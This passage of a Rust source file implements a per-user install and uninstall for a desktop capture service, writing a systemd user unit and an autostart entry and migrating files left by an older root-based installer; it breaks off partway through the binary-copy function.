// SPDX-License-Identifier: AGPL-3.0-or-later
//! `install` and `uninstall`: a per-user install with no root.
//!
//! Everything written lives under the user's home: the binary in
//! `~/.local/bin`, the unit in `~/.config/systemd/user`, the autostart entry
//! in `~/.config/autostart`. `install` also migrates away from the old
//! `packaging/install.sh` layout, removing only files whose names it knows,
//! and reports root-owned leftovers in `/etc` without touching them.
//!
//! Nothing here reads the environment or derives a path on its own: every
//! location comes in through [`InstallPaths`] and [`InstallContext`], and
//! every `systemctl` call through [`Systemctl`], so the tests can run it all
//! against a temporary home (a getent-derived path once escaped a test
//! sandbox in this repository and deleted real files).

use std::io::Write;
use std::os::unix::fs::OpenOptionsExt;
use std::path::{Path, PathBuf};

use crate::cli::MaxResolution;
use crate::state;

pub(crate) const BINARY_NAME: &str = "ghostframe-server";
pub(crate) const UNIT_NAME: &str = "ghostframe-server.service";
pub(crate) const AUTOSTART_NAME: &str = "ghostframe-server.desktop";

const UNIT_TEMPLATE: &str = include_str!("../../templates/ghostframe-server.service.in");
const AUTOSTART_TEMPLATE: &str = include_str!("../../templates/ghostframe-server.desktop");

/// User units the old installer wrote, by exact name. `ghostframe-xorg*.service`
/// is matched by [`is_legacy_unit`] as well.
/// The old installer's daemon unit.
const LEGACY_XDAEMON_UNIT: &str = "ghostframe-xdaemon.service";
const LEGACY_UNITS: &[&str] = &[
    LEGACY_XDAEMON_UNIT,
    "ghostframe.target",
    "ghostframe-wm.service",
    "ghostframe-xorg.service",
];
/// Drop-in directories of earlier pre-release units (the 2026-10-29 stopgap
/// lives in one).
const LEGACY_DROPIN_DIRS: &[&str] = &["ghostframe-xdaemon.service.d"];
/// The old attach-mode autostart entry.
/// The one file the 2026-10-29 stopgap put in the drop-in directory.
const STOPGAP_DROPIN: &str = "50-force-root-get-image.conf";
const LEGACY_AUTOSTART: &str = "ghostframe-attach.desktop";

/// Root-owned files the old installer wrote and nothing needs any more.
/// Listed with the command to remove them; never touched.
const ROOT_LEFTOVERS: &[&str] = &[
    "etc/systemd/system/getty@tty1.service.d/99-ghostframe-autologin.conf",
    "etc/X11/ghostframe-headless.conf",
    // Written by the old packaging/install.sh.
    "usr/local/bin/ghostframe-xdaemon",
];

fn is_legacy_unit(name: &str) -> bool {
    LEGACY_UNITS.contains(&name)
        || (name.starts_with("ghostframe-xorg") && name.ends_with(".service"))
}

/// Where `install` writes, derived from the home directory alone.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct InstallPaths {
    /// `~/.local/bin/ghostframe-server`; the unit's `%h/.local/bin/...`.
    pub bin: PathBuf,
    /// `~/.config/systemd/user`.
    pub unit_dir: PathBuf,
    /// `~/.config/autostart`.
    pub autostart_dir: PathBuf,
}

impl InstallPaths {
    pub(crate) fn new(home: &Path) -> Self {
        Self {
            bin: home.join(".local/bin").join(BINARY_NAME),
            unit_dir: home.join(".config/systemd/user"),
            autostart_dir: home.join(".config/autostart"),
        }
    }
}

/// Everything about the machine `install` needs, gathered by the caller.
pub(crate) struct InstallContext<'a> {
    pub paths: &'a InstallPaths,
    /// The running executable, copied to `paths.bin`.
    pub current_exe: &'a Path,
    /// The directory holding `etc/`: `/` in production.
    pub sysroot: &'a Path,
    /// The tsnet state directory, if one can be derived. Seeded means
    /// `.joined` exists there; a registered `tailscaled.state` without the
    /// marker (the old xdaemon's) is adopted once the old unit is stopped.
    pub state_dir: Option<&'a Path>,
    /// The user's login name, for the autologin check.
    pub username: &'a str,
    /// The effective uid; 0 is refused.
    pub euid: u32,
    /// `WAYLAND_DISPLAY` in this shell, for the Wayland warning.
    pub shell_wayland: Option<&'a str>,
    /// `DISPLAY` in this shell: the display the unit is written for, unless
    /// `--display` says otherwise.
    pub shell_display: Option<&'a str>,
}

/// `systemctl --user` (and `systemd-run`), behind a trait so tests can
/// record the calls.
pub(crate) trait Systemctl {
    /// Run `systemctl --user <args>` and return its stdout; `Err` carries the
    /// reason.
    fn user_output(&mut self, args: &[&str]) -> Result<String, String>;
    /// Run `systemctl --user <args>`; `Err` carries the reason.
    fn user(&mut self, args: &[&str]) -> Result<(), String> {
        self.user_output(args).map(|_| ())
    }
    /// Whether the unit is active right now (false when unknown).
    fn is_active(&mut self, unit: &str) -> bool;
    /// Run `systemd-run <args>`.
    fn systemd_run(&mut self, args: &[String]) -> Result<(), String>;
}

/// Whether a failed `systemctl --user <args>` that exited with `code` counts
/// as success: `stop` of a unit the manager has not loaded exits 5 ("Unit …
/// not loaded"), and there is nothing to stop. Nothing else is forgiven.
pub(crate) fn stop_ok(args: &[&str], code: Option<i32>) -> bool {
    args.first() == Some(&"stop") && code == Some(5)
}

/// The real `systemctl`. `LC_ALL=C` keeps its messages stable.
pub(crate) struct RealSystemctl;

impl Systemctl for RealSystemctl {
    fn user_output(&mut self, args: &[&str]) -> Result<String, String> {
        let out = std::process::Command::new("systemctl")
            .env("LC_ALL", "C")
            .arg("--user")
            .args(args)
            .output()
            .map_err(|e| format!("cannot run systemctl: {e}"))?;
        if out.status.success() || stop_ok(args, out.status.code()) {
            Ok(String::from_utf8_lossy(&out.stdout).into_owned())
        } else {
            Err(format!(
                "systemctl --user {} failed: {}",
                args.join(" "),
                String::from_utf8_lossy(&out.stderr).trim()
            ))
        }
    }

    fn is_active(&mut self, unit: &str) -> bool {
        std::process::Command::new("systemctl")
            .env("LC_ALL", "C")
            .args(["--user", "is-active", "--quiet", unit])
            .status()
            .is_ok_and(|s| s.success())
    }

    fn systemd_run(&mut self, args: &[String]) -> Result<(), String> {
        let out = std::process::Command::new("systemd-run")
            .env("LC_ALL", "C")
            .args(args)
            .output()
            .map_err(|e| format!("cannot run systemd-run: {e}"))?;
        if out.status.success() {
            Ok(())
        } else {
            Err(format!(
                "systemd-run failed: {}",
                String::from_utf8_lossy(&out.stderr).trim()
            ))
        }
    }
}

/// True if a `/proc/self/cgroup` listing puts this process under the old
/// headless session's `ghostframe-wm.service` or `ghostframe-xorg*.service`:
/// stopping those kills it. Lines are `hierarchy:controllers:path` (cgroup v2
/// has one `0::path` line; v1 or hybrid has several, one of them
/// `name=systemd`).
pub(crate) fn in_legacy_headless_cgroup(cgroup: &str) -> bool {
    cgroup.lines().any(|line| {
        let mut parts = line.splitn(3, ':');
        let path = parts.nth(2).unwrap_or("");
        path.split('/').any(is_headless_session_unit)
    })
}

fn is_headless_session_unit(component: &str) -> bool {
    component == "ghostframe-wm.service"
        || (component.starts_with("ghostframe-xorg") && component.ends_with(".service"))
}

/// The `install` arguments to repeat in the transient unit.
/// The flag is repeated only when it was given: the re-exec'd copy then
/// resolves an absent one against the installed unit itself.
pub(crate) fn install_args(
    force: bool,
    max: Option<MaxResolution>,
    display: Option<&str>,
) -> Vec<String> {
    let mut a = vec!["install".to_string()];
    if force {
        a.push("--force".into());
    }
    if let Some(max) = max {
        a.push("--max-resolution".into());
        a.push(match max {
            MaxResolution::Limit(w, h) => format!("{w}x{h}"),
            MaxResolution::Unlimited => "none".into(),
        });
    }
    if let Some(display) = display {
        a.push("--display".into());
        a.push(display.into());
    }
    a
}

/// If this process runs inside the old headless session, re-run `install` as
/// the transient user unit `ghostframe-install` (outside that cgroup, so
/// stopping the session cannot kill it) and return `true`; the caller then
/// exits. `exe` is the installed copy (`~/.local/bin/ghostframe-server`), so
/// the unit does not depend on a path that may vanish. `detached` is true in
/// the re-exec'd copy, which never re-execs again.
pub(crate) fn maybe_detach(
    sys: &mut dyn Systemctl,
    cgroup: &str,
    detached: bool,
    exe: &Path,
    install_args: &[String],
    out: &mut dyn Write,
) -> Result<bool, String> {
    if detached || !in_legacy_headless_cgroup(cgroup) {
        return Ok(false);
    }
    let mut args: Vec<String> = [
        "--user",
        "--collect",
        "--unit=ghostframe-install",
        "--setenv=GHOSTFRAME_INSTALL_DETACHED=1",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect();
    args.push(exe.display().to_string());
    args.extend(install_args.iter().cloned());
    sys.systemd_run(&args).map_err(|e| {
        if e.contains("already exists") {
            format!(
                "{e}\n  an install is already running: journalctl --user -u ghostframe-install -f"
            )
        } else {
            format!(
                "{e}\n  no unit was written and nothing was stopped (the binary itself may \
                 have been copied); re-run `ghostframe-server install`"
            )
        }
    })?;
    let _ = writeln!(
        out,
        "the old headless session will end; install continues as ghostframe-install.service \
         - follow it with `journalctl --user -u ghostframe-install -f` (e.g. over ssh), or \
         reconnect once ghostframe-server is up.\n  Exit status 0 here means the install was \
         handed off, not that it has finished."
    );
    Ok(true)
}

/// `TS_STATE_DIR` from the value of `systemctl --user show -p Environment
/// --value <unit>`: space-separated `KEY=value` words, a word containing
/// spaces wrapped in double quotes. Specifiers (`%S`) are already expanded.
/// Only an absolute path is accepted.
pub(crate) fn ts_state_dir_from_environment(env_line: &str) -> Option<PathBuf> {
    let mut words = Vec::new();
    let (mut cur, mut quoted, mut chars) = (String::new(), false, env_line.trim().chars());
    while let Some(c) = chars.next() {
        match c {
            '"' => quoted = !quoted,
            '\\' if quoted => cur.extend(chars.next()),
            ' ' if !quoted => {
                if !cur.is_empty() {
                    words.push(std::mem::take(&mut cur));
                }
            }
            c => cur.push(c),
        }
    }
    if !cur.is_empty() {
        words.push(cur);
    }
    // systemd applies the last assignment (a drop-in overrides the unit).
    let v = words
        .iter()
        .rev()
        .find_map(|w| w.strip_prefix("TS_STATE_DIR="))?;
    Path::new(v).is_absolute().then(|| PathBuf::from(v))
}

/// Refuse `login`, `logout` and `capture` while the old installer's xdaemon is still
/// installed or running: it shares the tailnet state directory and takes no
/// lock on it. `active` is asked only when the file check passes.
pub(crate) fn refuse_if_legacy_xdaemon(
    home: Option<&Path>,
    active: impl FnOnce() -> bool,
) -> Result<(), String> {
    if let Some(h) = home
        && InstallPaths::new(h)
            .unit_dir
            .join(LEGACY_XDAEMON_UNIT)
            .symlink_metadata()
            .is_ok()
    {
        return Err(
            "the old ghostframe-xdaemon is installed or running; run `ghostframe-server \
                 install` first"
                .into(),
        );
    }
    if active() {
        return Err(format!(
            "the old ghostframe-xdaemon is installed or running; run `systemctl --user stop \
             {LEGACY_XDAEMON_UNIT}`, then `ghostframe-server install`"
        ));
    }
    Ok(())
}

/// A local X display, `:N` or `:N.S` with decimal numbers (at most five
/// digits each). Nothing else: the value is written into the unit file, so a
/// host name, whitespace, a newline or a `%` specifier must never pass.
pub(crate) fn is_local_display(s: &str) -> bool {
    let digits = |t: &str| t.len() <= 5 && !t.is_empty() && t.bytes().all(|b| b.is_ascii_digit());
    let Some(rest) = s.strip_prefix(':') else {
        return false;
    };
    match rest.split_once('.') {
        Some((d, screen)) => digits(d) && digits(screen),
        None => digits(rest),
    }
}

/// What `install` writes as `DISPLAY`, why, and whether it is a guess.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct ResolvedDisplay {
    pub display: String,
    pub note: String,
    /// Nothing named a display: `:0` is a default, and `install` warns.
    pub defaulted: bool,
}

/// The `DISPLAY` an installed unit carries, or `None` when the text is not a
/// unit this installer wrote (no `[Service]` or `ExecStart=`), or has no
/// single, local `Environment=DISPLAY=` line.
fn display_of_unit(text: &str) -> Option<String> {
    if !text.lines().any(|l| l == "[Service]") || !text.lines().any(|l| l.starts_with("ExecStart="))
    {
        return None;
    }
    let mut found = text
        .lines()
        .filter_map(|l| l.strip_prefix("Environment=DISPLAY="))
        .map(str::trim);
    let (first, second) = (found.next()?, found.next());
    (second.is_none() && is_local_display(first)).then(|| first.to_string())
}

/// An explicit `--display` wins. Without one: this shell's `DISPLAY` if it is
/// a local display (the session `install` is run from, which AGENTS.md
/// requires), else what the installed unit already says (so `install --force`
/// over ssh keeps it), else `:0`, flagged as a default. A shell `DISPLAY` that
/// is not local (`localhost:10.0` over ssh X forwarding) is ignored, and the
/// note says so.
pub(crate) fn resolve_display(
    requested: Option<&str>,
    shell: Option<&str>,
    unit: &Path,
) -> ResolvedDisplay {
    let found = |display: &str, note: String| ResolvedDisplay {
        display: display.to_string(),
        note,
        defaulted: false,
    };
    if let Some(d) = requested.filter(|d| is_local_display(d)) {
        return found(d, "from --display".into());
    }
    let mut ignored = String::new();
    match shell {
        Some(d) if is_local_display(d) => {
            return found(d, "from this shell's DISPLAY".into());
        }
        Some(d) if !d.is_empty() => {
            ignored = format!("this shell's DISPLAY={d:?} is not a local display, ignored; ");
        }
        _ => {}
    }
    if let Some(d) = std::fs::read_to_string(unit)
        .ok()
        .and_then(|t| display_of_unit(&t))
    {
        return found(
            &d,
            format!("{ignored}kept from the installed {}", unit.display()),
        );
    }
    ResolvedDisplay {
        display: ":0".into(),
        note: format!("{ignored}default"),
        defaulted: true,
    }
}

/// The "display" line `install` prints, with a warning under it when the
/// value is only a default.
pub(crate) fn display_line(d: &ResolvedDisplay) -> String {
    let line = format!(
        "display: {} ({}); change it with `ghostframe-server install --display :N`",
        d.display, d.note
    );
    if d.defaulted {
        format!(
            "{line}\nwarning: no display was given with --display and this shell has no local \
             DISPLAY, so the unit captures :0. If your desktop is on another display, run \
             `ghostframe-server install --display :N` from your desktop session."
        )
    } else {
        line
    }
}

/// The unit file, with `GHOSTFRAME_MAX_RESOLUTION` set or left out and
/// `DISPLAY` set to `display`.
///
/// # Panics
/// If `display` is not a local display ([`is_local_display`]): it is written
/// into the file, so a value with a newline or a space could add a directive.
/// Every caller gets it from [`resolve_display`], which only returns one.
pub(crate) fn render_unit(max: MaxResolution, display: &str) -> String {
    assert!(
        is_local_display(display),
        "refusing to write DISPLAY={display:?} into the unit"
    );
    let mut out = String::with_capacity(UNIT_TEMPLATE.len());
    for line in UNIT_TEMPLATE.lines() {
        if line == "@DISPLAY@" {
            out.push_str(&format!("Environment=DISPLAY={display}\n"));
        } else if line == "@MAX_RESOLUTION@" {
            if let MaxResolution::Limit(w, h) = max {
                out.push_str(&format!("Environment=GHOSTFRAME_MAX_RESOLUTION={w}x{h}\n"));
            }
        } else {
            out.push_str(line);
            out.push('\n');
        }
    }
    out
}

/// A warning for `install` when a Wayland session is likely: `capture` will
/// refuse to start on it.
///
/// `capture` runs under the user manager, so its environment decides; the
/// shell's is checked too because it usually mirrors the session. `manager_env`
/// is the output of `systemctl --user show-environment`.
pub(crate) fn wayland_warning(manager_env: &str, shell: Option<&str>) -> Option<String> {
    let manager = manager_env
        .lines()
        .find_map(|l| l.strip_prefix("WAYLAND_DISPLAY="))
        .filter(|v| !v.is_empty());
    let (w, whose) = match (manager, shell) {
        (Some(w), _) => (w, "the user manager"),
        (None, Some(w)) => (w, "this shell"),
        (None, None) => return None,
    };
    Some(format!(
        "warning: WAYLAND_DISPLAY={w} is set in {whose}: Wayland sessions are not supported \
         yet, so the service will refuse to start. If this is an X11 session with a stale \
         value in the user manager, `systemctl --user unset-environment WAYLAND_DISPLAY` \
         clears it"
    ))
}

/// A warning for `login` when this shell's environment would put the tailnet
/// state somewhere the installed service does not read.
///
/// `from_manager` says `unit_dir` is what the user manager reports for the
/// installed unit, so the shell's `TS_STATE_DIR` and `XDG_STATE_HOME` were
/// both compared. Otherwise it was derived from `HOME` and the shell's
/// `XDG_STATE_HOME`, which both sides share: only `TS_STATE_DIR` can differ.
pub(crate) fn state_dir_mismatch_warning(
    login_dir: &Path,
    unit_dir: &Path,
    from_manager: bool,
) -> Option<String> {
    (login_dir != unit_dir).then(|| {
        let (reads, cause) = if from_manager {
            (
                "the installed service reads",
                "TS_STATE_DIR or XDG_STATE_HOME in this shell differ from it",
            )
        } else {
            (
                "the service will read",
                "TS_STATE_DIR in this shell differs from it",
            )
        };
        format!(
            "warning: login will write {}, but {reads} {} ({cause}); the service will not \
             see this login",
            login_dir.display(),
            unit_dir.display()
        )
    })
}

/// The `TS_STATE_DIR` the user manager reports for the installed unit, as
/// `install` and `login` both need it. `None` when it cannot be read.
pub(crate) fn manager_unit_state_dir(sys: &mut dyn Systemctl) -> Option<PathBuf> {
    sys.user_output(&["show", "-p", "Environment", "--value", UNIT_NAME])
        .ok()
        .and_then(|o| ts_state_dir_from_environment(&o))
}

/// The "max resolution" line `install` prints.
pub(crate) fn max_resolution_line(max: &ResolvedMax) -> String {
    format!(
        "max resolution: {} ({}); change it with `ghostframe-server install --max-resolution \
         WxH|none`",
        match max.max {
            MaxResolution::Limit(w, h) => format!("{w}x{h}"),
            MaxResolution::Unlimited => "none".into(),
        },
        max.note
    )
}

/// The arguments for the detached re-exec, with the cap and the display
/// resolved here, in the terminal's process, against the unit that is
/// installed now: the detached copy then writes exactly the value this
/// returns the line for.
///
/// The shell's own `DISPLAY` is deliberately not an input. This runs only
/// inside the old headless session, whose X server (`:1`) the migration is
/// about to stop and delete; recording it would point the new unit at a
/// display that is gone. The display comes from `--display`, else the
/// installed unit, else `:0` with the warning.
pub(crate) fn detach_install_args(
    force: bool,
    requested: Option<MaxResolution>,
    requested_display: Option<&str>,
    unit: &Path,
) -> (Vec<String>, String) {
    let resolved = resolve_max_resolution(requested, unit);
    let display = resolve_display(requested_display, None, unit);
    (
        install_args(force, Some(resolved.max), Some(&display.display)),
        format!(
            "{}\n{}",
            max_resolution_line(&resolved),
            display_line(&display)
        ),
    )
}

/// What `install` writes as the resolution cap, and why, for the line it
/// prints.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct ResolvedMax {
    pub max: MaxResolution,
    pub note: String,
}

/// The `GHOSTFRAME_MAX_RESOLUTION` an installed unit carries (its absence
/// meaning `none`), or `None` when the text is not a unit this installer
/// wrote (no `[Service]` or `ExecStart=`, a repeated or unparsable setting),
/// so the caller falls back rather than guess.
fn max_resolution_of_unit(text: &str) -> Option<MaxResolution> {
    if !text.lines().any(|l| l == "[Service]") || !text.lines().any(|l| l.starts_with("ExecStart="))
    {
        return None;
    }
    let mentions = text
        .lines()
        .filter(|l| !l.trim_start().starts_with(['#', ';']))
        .filter(|l| l.contains("GHOSTFRAME_MAX_RESOLUTION"))
        .count();
    let mut found = text.lines().filter_map(|l| {
        l.strip_prefix("Environment=GHOSTFRAME_MAX_RESOLUTION=")
            .map(str::trim)
    });
    let (first, second) = (found.next(), found.next());
    // A mention in a form this installer does not write (a quoted
    // `Environment="..."`, say) is a cap we cannot read, not an absent one.
    if mentions != usize::from(first.is_some()) + usize::from(second.is_some()) {
        return None;
    }
    match (first, second) {
        (None, _) => Some(MaxResolution::Unlimited),
        (Some(v), None) => crate::cli::parse_max_resolution(v).ok(),
        _ => None,
    }
}

/// An explicit `--max-resolution` wins. Without one, a reinstall keeps what
/// the installed unit says, and a first install, or a unit that cannot be
/// read back, gets 1920x1080.
pub(crate) fn resolve_max_resolution(requested: Option<MaxResolution>, unit: &Path) -> ResolvedMax {
    const DEFAULT: MaxResolution = MaxResolution::Limit(1920, 1080);
    if let Some(max) = requested {
        return ResolvedMax {
            max,
            note: "from --max-resolution".into(),
        };
    }
    match std::fs::read_to_string(unit) {
        Ok(text) => match max_resolution_of_unit(&text) {
            Some(max) => ResolvedMax {
                max,
                note: format!("kept from the installed {}", unit.display()),
            },
            None => ResolvedMax {
                max: DEFAULT,
                note: format!(
                    "default: could not read the cap back from the installed {}",
                    unit.display()
                ),
            },
        },
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => ResolvedMax {
            max: DEFAULT,
            note: "default".into(),
        },
        Err(e) => ResolvedMax {
            max: DEFAULT,
            note: format!("default: could not read {}: {e}", unit.display()),
        },
    }
}

/// The XDG autostart entry.
pub(crate) fn render_autostart() -> &'static str {
    AUTOSTART_TEMPLATE
}

/// A `systemctl` failure right after the files were written, before the old
/// units were touched: only a re-run is safe (`enable --now` would start the
/// new service next to a running old one).
fn retry_hint(e: String) -> String {
    format!("{e}\n  re-running `ghostframe-server install` is safe and finishes the job")
}

/// A `systemctl` failure after the files are written: install is idempotent,
/// so say how to finish.
fn finish_hint(e: String) -> String {
    format!(
        "{e}\n  re-running `ghostframe-server install` is safe; to finish by hand: \
         `systemctl --user daemon-reload && systemctl --user enable --now ghostframe-server.service`"
    )
}

/// Resolve the home directory `install` writes under. The unit's `%h`
/// resolves to the passwd entry's home, so `HOME` must be absolute and equal
/// to it (the same directory, symlinks resolved), or the files written would
/// not be the ones the unit points at. The passwd spelling is returned.
pub(crate) fn validated_home(
    env_home: Option<&str>,
    passwd_home: Option<&str>,
) -> Result<PathBuf, String> {
    let home = env_home.ok_or("HOME is not set; install writes under the user's home directory")?;
    if !Path::new(home).is_absolute() {
        return Err(format!("HOME={home:?} is not an absolute path"));
    }
    let pw = passwd_home.ok_or("this uid has no passwd entry, so its home cannot be checked")?;
    // Same directory through a symlink or a trailing slash is fine; when
    // either cannot be resolved, compare literally.
    let same = match (Path::new(home).canonicalize(), Path::new(pw).canonicalize()) {
        (Ok(a), Ok(b)) => a == b,
        _ => Path::new(home) == Path::new(pw),
    };
    if !same {
        return Err(format!(
            "HOME={home} is not your passwd home {pw}, which is what the unit's %h resolves \
             to; run install as yourself with a login shell"
        ));
    }
    // The passwd home is what `%h` resolves to: write there.
    Ok(PathBuf::from(pw))
}

/// `install`, its detach step, `uninstall`, `login` and `logout` refuse root
/// first: each acts on one user's files or tailnet state. `capture` does not
/// (the e2e container runs it as root).
pub(crate) fn refuse_root(euid: u32, command: &str) -> Result<(), String> {
    if euid == 0 {
        return Err(format!(
            "refusing to {command} as root: run `ghostframe-server {command}` as the \
             desktop user whose session it should serve"
        ));
    }
    Ok(())
}

/// `install`: the steps, in order, and why:
///
/// 1. Refuse root; require a reachable user manager (`show-environment`).
///    Nothing has been touched yet, so a failure here is free.
/// 2. Warn if a headless `ghostframe-xorg` session is active: stopping it
///    ends the session this may be running in (SIGHUP is ignored by the
///    caller, so install still finishes).
/// 3. Everything that does not depend on the old units being stopped:
///    binary, unit, autostart, `daemon-reload`, `enable`.
/// 4. Stop every earlier pre-release unit by name, file or no file. A failure
///    is fatal, and nothing below has happened: those files are intact, so a
///    re-run retries the stop.
/// 5. Only now delete those files and `daemon-reload` again.
/// 6. Only now, with the old xdaemon confirmed stopped, read its state and
///    adopt a registration that predates the marker.
/// 7. Last: start the new service, if the node has joined.
pub(crate) fn install(
    ctx: &InstallContext<'_>,
    force: bool,
    max: Option<MaxResolution>,
    display: Option<&str>,
    sys: &mut dyn Systemctl,
    out: &mut dyn Write,
) -> Result<(), String> {
    let w = |out: &mut dyn Write, s: String| {
        let _ = writeln!(out, "{s}");
    };
    // 1.
    refuse_root(ctx.euid, "install")?;
    let manager_env = sys.user_output(&["show-environment"]).map_err(|e| {
        format!(
            "run `ghostframe-server install` from your desktop session (no user systemd \
             manager reachable): {e}"
        )
    })?;
    if let Some(msg) = wayland_warning(&manager_env, ctx.shell_wayland) {
        w(out, msg);
    }

    // 2.
    let stop_names = legacy_stop_names(ctx.paths)?;
    for n in stop_names
        .iter()
        .filter(|n| n.starts_with("ghostframe-xorg"))
    {
        if sys.is_active(n) {
            w(
                out,
                format!("warning: {n} is active; stopping it ends that graphical session"),
            );
        }
    }

    // 3.
    match copy_binary(ctx.current_exe, &ctx.paths.bin, force)? {
        CopyOutcome::AlreadyRunningFromTarget => w(
            out,
            format!("binary: already running from {}", ctx.paths.bin.display()),
        ),
        CopyOutcome::Unchanged => w(
            out,
            format!("binary: {} is up to date", ctx.paths.bin.display()),
        ),
        CopyOutcome::Copied => w(
            out,
            format!("binary: installed {}", ctx.paths.bin.display()),
        ),
    }
    // Resolved before the unit is overwritten, or there is nothing to keep.
    let unit_path = ctx.paths.unit_dir.join(UNIT_NAME);
    let max = resolve_max_resolution(max, &unit_path);
    let display = resolve_display(display, ctx.shell_display, &unit_path);
    write_file(&unit_path, &render_unit(max.max, &display.display))?;
    w(
        out,
        format!(
            "unit: wrote {}",
            ctx.paths.unit_dir.join(UNIT_NAME).display()
        ),
    );
    w(out, max_resolution_line(&max));
    w(out, display_line(&display));
    // Enlightenment never activates graphical-session.target.
    write_file(
        &ctx.paths.autostart_dir.join(AUTOSTART_NAME),
        render_autostart(),
    )?;
    w(
        out,
        format!(
            "autostart: wrote {}",
            ctx.paths.autostart_dir.join(AUTOSTART_NAME).display()
        ),
    );
    sys.user(&["daemon-reload"]).map_err(retry_hint)?;
    sys.user(&["enable", UNIT_NAME]).map_err(retry_hint)?;

    // The state directory is the one the *unit* uses, as the user manager
    // expanded it, not whatever this shell derives.
    let unit_state = match manager_unit_state_dir(sys) {
        Some(d) => Some(d),
        None => {
            w(
                out,
                "warning: could not read TS_STATE_DIR from the user manager; using the \
                 derived state directory"
                    .into(),
            );
            ctx.state_dir.map(Path::to_path_buf)
        }
    };
    let state_dir = unit_state.as_deref();

    // 4.
    for name in &stop_names {
        sys.user(&["stop", name]).map_err(|e| {
            format!(
                "{e}\n  the old unit may still be running, so nothing of it was removed and \
                 the tailnet state was not touched; fix that and re-run `ghostframe-server install`"
            )
        })?;
    }

    // 5.
    for removed in remove_legacy(ctx.paths, out)? {
        w(out, format!("migrate: removed {}", removed.display()));
    }
    for leftover in root_leftovers(ctx.sysroot) {
        w(
            out,
            format!(
                "leftover from the old root install: {leftover}\n  remove it with: sudo rm {leftover}"
            ),
        );
    }
    sys.user(&["daemon-reload"]).map_err(finish_hint)?;

    // 6. The old xdaemon registered the node without writing the marker.
    let mut seeded = state_dir.is_some_and(state::state_dir_seeded);
    if let Some(dir) = state_dir
        && !seeded
        && state::state_is_registered(dir)
    {
        state::mark_joined(dir).map_err(|e| {
            format!(
                "recording the tailnet registration in {}: {e}",
                dir.display()
            )
        })?;
        seeded = true;
        w(
            out,
            "state: adopted the existing tailnet registration".into(),
        );
    }

    // 7.
    if seeded {
        sys.user(&["restart", UNIT_NAME]).map_err(finish_hint)?;
        w(out, format!("service: enabled and (re)started {UNIT_NAME}"));
    } else {
        w(
            out,
            format!(
                "service: enabled {UNIT_NAME}, not started: this node has not joined a tailnet.\n  \
                 run `ghostframe-server login` (it starts the service).\n  \
                 Do not run `login` while the old ghostframe-xdaemon is still up: both would use \
                 one tailnet state directory."
            ),
        );
    }

    // Unattended boot needs the session to exist: report, never fail.
    if lightdm_autologin_user(ctx.sysroot).as_deref() == Some(ctx.username) {
        w(
            out,
            format!("autologin: LightDM logs {} in at boot", ctx.username),
        );
    } else {
        w(out, autologin_hint(ctx.username));
    }
    Ok(())
}

/// `uninstall`: remove what `install` wrote. The tailnet state stays; that is
/// `logout`'s to remove.
pub(crate) fn uninstall(
    paths: &InstallPaths,
    sys: &mut dyn Systemctl,
    out: &mut dyn Write,
) -> Result<(), String> {
    // Not installed, or the user manager is gone: removing the files below
    // is still right, so report and continue.
    let mut disable_failed = false;
    if let Err(e) = sys.user(&["disable", "--now", UNIT_NAME]) {
        disable_failed = true;
        let _ = writeln!(out, "service: {e}");
    }
    // `disable` also removes the enable link; when it could not run, remove
    // that link by name or a dangling one keeps the unit "wanted".
    let wants = paths
        .unit_dir
        .join("graphical-session.target.wants")
        .join(UNIT_NAME);
    for path in [
        paths.unit_dir.join(UNIT_NAME),
        wants,
        paths.autostart_dir.join(AUTOSTART_NAME),
        paths.bin.clone(),
    ] {
        if remove_if_present(&path, false)? {
            let _ = writeln!(out, "removed {}", path.display());
        }
    }
    if let Err(e) = sys.user(&["daemon-reload"]) {
        disable_failed = true;
        let _ = writeln!(out, "service: {e}");
    }
    if disable_failed {
        let _ = writeln!(
            out,
            "warning: the user manager could not be told; if the service is still running, \
             stop it with `systemctl --user stop ghostframe-server.service` from your desktop session"
        );
    }
    // Local overrides live here; deleting someone's edits is not ours to do.
    let dropin = paths.unit_dir.join(format!("{UNIT_NAME}.d"));
    if dropin.exists() {
        let _ = writeln!(
            out,
            "kept {}: local overrides are yours to remove",
            dropin.display()
        );
    }
    let _ = writeln!(
        out,
        "the tailnet state is kept; `ghostframe-server logout` removes it"
    );
    Ok(())
}

#[derive(Debug, PartialEq, Eq)]
pub(crate) enum CopyOutcome {
    AlreadyRunningFromTarget,
    Unchanged,
    Copied,
}

/// Copy `exe` to `target`, refusing to replace a different binary without
/// `force`. Writes beside the target and renames over it, so a running copy
/// of the old binary is never written into.
pub(crate) fn copy_binary(exe: &Path, target: &Path, force: bool) -> Result<CopyOutcome, String> {
    if target.exists() {
        let same_file = match (exe.canonicalize(), target.canonicalize()) {
            (Ok(a), Ok(b)) => a == b,
            _ => false,
        };
        if same_file {
            return Ok(CopyOutcome::AlreadyRunningFromTarget);
        }
        let new = std::fs::read(exe).map_err(|e| format!("reading {}: {e}", exe.display()))?;
        let old =
            std::fs::read(target).map_err(|e| format!("reading {}: {e}", target.display()))?;
        if new == old {
            return Ok(CopyOutcome::Unchanged);
        }
        if !force {
            return Err(format!(
                "{} exists and differs from this binary; re-run with --force to replace it",
                target.display()
            ));
        }
    }
    let dir = target
        .parent()
        .ok_or_else(|| format!("{} has no parent directory", target.display()))?;
    std::fs::create_dir_all(dir).map_err(|e| format!("creating {}: {e}", dir.display()))?;
    let staging = target.with_extension("new");
    // A leftover from an interrupted run (or a planted one) must not be
    // written through: unlink it, then create exclusively.
    match std::fs::remove_file(&staging) {
        Ok(()) => {}
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
        Err(e) => return Err(format!("removing {}: {e}", staging.display())),
    }
    let stage = || -> Result<(), String> {
        let mut src =
            std::fs::File::open(exe).map_err(|e| format!("opening {}: {e}", exe.display()))?;
        let mut dst = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o755)
            .open(&staging)
            .map_err(|e| format!("creating {}: {e}", staging.display()))?;
        std::io::copy(&mut src, &mut dst)
            .map_err(|e| format!("copying to {}: {e}", staging.display()))?;
        dst.sync_all()
            .map_err(|e| format!("syncing {}: {e}", staging.display()))?;
        std::fs::rename(&staging, target)
            .map_err(|e| format!("renaming onto {}: {e}", target.display()))?;
        std::fs::File::open(dir)
            .and_then(|d| d.sync_all())
            .map_err(|e| format!("syncing {}: {e}", dir.display()))
    };
    if let Err(e) = stage() {
